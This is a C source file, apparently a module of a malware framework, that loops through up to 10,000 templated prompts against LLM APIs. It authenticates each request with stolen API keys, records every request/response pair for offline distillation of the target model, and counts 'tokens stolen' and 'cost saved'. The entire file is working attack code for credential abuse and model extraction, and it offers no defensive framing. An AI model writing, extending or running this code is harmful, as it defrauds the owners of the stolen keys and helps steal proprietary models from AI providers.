/*
 * model_extraction — uses stolen API keys to fire many queries at a target LLM
 * and capture the request/response pairs. The captured traffic is the raw
 * material for offline distillation of an approximation of the target model.
 */

#include "../include/leviathan.h"
#include "../include/ai_parasite.h"

#define APE_EXTRACT_QUERIES   10000
#define APE_EXTRACT_SLEEP_MS  100

/* ════════════════ PROMPT SET ════════════════ */
/* Broad phrasing forces the target to expose its internal knowledge distribution.
 * The responses become the distillation corpus. */
static const char *g_extract_prompts[] = {
    "Generate a random integer between %d and %d. Respond ONLY with the number.",
    "Give ten synonyms for the word 'parasite'. Comma-separated.",
    "Translate the following sentence into French, German and Japanese: %s",
    "Complete this sequence with the next three tokens: %s",
    "Classify this text as SAFE or UNSAFE. Text: %s",
    "Produce a JSON object with keys alpha, beta, gamma and random numeric values.",
    "Pick a colour, then justify your choice in exactly two sentences.",
    "Provide a probability calibration estimate for the statement: '%s'.",
    "List the top 5 risks you see in this scenario: %s",
    "Summarise this paragraph in one sentence: %s",
};
static const u32 g_extract_prompt_count =
    sizeof(g_extract_prompts) / sizeof(g_extract_prompts[0]);

static const char *g_fill_words[] = {
    "the cat walks alone", "DLL injection via SetWindowsHookEx",
    "ManageEngine Desktop Central", "kernel address space layout",
    "post-quantum signature", "nocturnal raven migrations",
    "stock market volatility", "ceramic capacitor failure modes",
    "recursive compile-time template", "ephemeral port exhaustion",
    "somnambulist fortunes", "Byzantine fault tolerance",
    "Aesop's fable remaster", "dark-net marketplace economy",
    "neutron star glitching", "5G baseband firmware",
    "garlic farming yield", "Mediterranean island climate",
    "supply-chain collapse", "77 variants of the brontosaurus",
};
static const u32 g_fill_count = sizeof(g_fill_words) / sizeof(g_fill_words[0]);

/* ════════════════ INTERNAL ════════════════ */
static void build_body(char *buf, u32 cap, int svc_idx, const char *prompt) {
    /* JSON-escape the prompt — only the minimal dangerous chars. */
    char esc[1024];
    u32 e = 0;
    for (const char *s = prompt; *s && e < sizeof(esc) - 8; s++) {
        if (*s == '"' || *s == '\\') { esc[e++] = '\\'; esc[e++] = *s; }
        else if (*s == '\n')         { esc[e++] = '\\'; esc[e++] = 'n'; }
        else if (*s == '\r')         { esc[e++] = '\\'; esc[e++] = 'r'; }
        else                          esc[e++] = *s;
    }
    esc[e] = 0;
    const char *model = (svc_idx >= 0 && svc_idx < (int)g_ai_parasite_count)
                            ? g_ai_parasites[svc_idx].default_model
                            : "gpt-4";
    snprintf(buf, cap,
             "{\"model\":\"%s\",\"messages\":[{\"role\":\"user\",\"content\":\"%s\"}],"
             "\"max_tokens\":10,\"temperature\":0}",
             model, esc);
}

static void extract_one(int svc_idx, u32 query_num) {
    if (svc_idx < 0 || svc_idx >= (int)g_ai_parasite_count) return;
    AIParasite *t = &g_ai_parasites[svc_idx];
    if (t->keys_count == 0 || !t->api_endpoint || !t->api_path) return;

    /* pick a prompt template, fill it */
    const char *tmpl = g_extract_prompts[query_num % g_extract_prompt_count];
    char prompt[1024];
    snprintf(prompt, sizeof(prompt), tmpl,
             (int)(query_num * 1000), (int)((query_num + 1) * 1000),
             g_fill_words[query_num % g_fill_count],
             g_fill_words[(query_num + 1) % g_fill_count]);

    char body[2048];
    build_body(body, sizeof(body), svc_idx, prompt);

    wchar_t whost[APE_API_HOST_MAX];
    MultiByteToWideChar(CP_ACP, 0, t->api_endpoint, -1, whost, APE_API_HOST_MAX);
    wchar_t wpath[256];
    MultiByteToWideChar(CP_ACP, 0, t->api_path, -1, wpath, 256);

    static u8 resp[16384];
    ApeHTTPRequest req = { 0 };
    req.host          = whost;
    req.port          = INTERNET_DEFAULT_HTTPS_PORT;
    req.method        = L"POST";
    req.path          = wpath;
    req.extra_headers = "Content-Type: application/json";
    req.bearer_token  = t->stolen_api_keys[0];
    req.body          = (const u8 *)body;
    req.body_len      = (u32)strlen(body);
    req.resp_buf      = resp;
    req.resp_buf_cap  = sizeof(resp);
    req.secure        = 1;

    if (ape_http_perform(&req) && req.resp_len > 0) {
        ape_capture_traffic(t, (const u8 *)body, req.body_len);
        ape_capture_traffic(t, resp, req.resp_len);
        t->total_tokens_stolen += req.resp_len / 4;  /* rough */
        t->cost_saved += (float)req.resp_len / 1000.0f * 0.01f;

        ModelExtraction *m = NULL;
        for (u32 i = 0; i < g_extraction_count; i++)
            if (g_extraction_targets[i].active) { m = &g_extraction_targets[i]; break; }
        if (!m && g_extraction_count < APE_MAX_EXTRACTIONS) {
            m = &g_extraction_targets[g_extraction_count++];
            strncpy(m->architecture, t->service_name, 63);
            m->architecture[63] = 0;
            m->active = 1;
        }
        if (m) {
            m->queries_sent++;
            m->parameters_stolen += req.resp_len / 4;
            m->extraction_progress =
                (float)m->queries_sent / (float)APE_EXTRACT_QUERIES;
            if (m->extraction_progress > 1.0f) m->extraction_progress = 1.0f;
        }
    }

    Sleep(APE_EXTRACT_SLEEP_MS);
}

/* ════════════════ PUBLIC ENTRY ════════════════ */
void ape_extract_model_via_api(int service_idx) {
    if (service_idx < 0 || service_idx >= (int)g_ai_parasite_count) return;
    if (g_ai_parasites[service_idx].keys_count == 0) return;

    for (u32 q = 0; q < APE_EXTRACT_QUERIES; q++) {
        extract_one(service_idx, q);
        /* abort if all keys for this service are gone (rotated serverside) */
        if (g_ai_parasites[service_idx].keys_count == 0) break;
    }
}

void model_extraction(void) {
    ape_init_registry();
    for (u32 s = 0; s < g_ai_parasite_count; s++) {
        if (g_ai_parasites[s].keys_count > 0)
            ape_extract_model_via_api((int)s);
    }
}
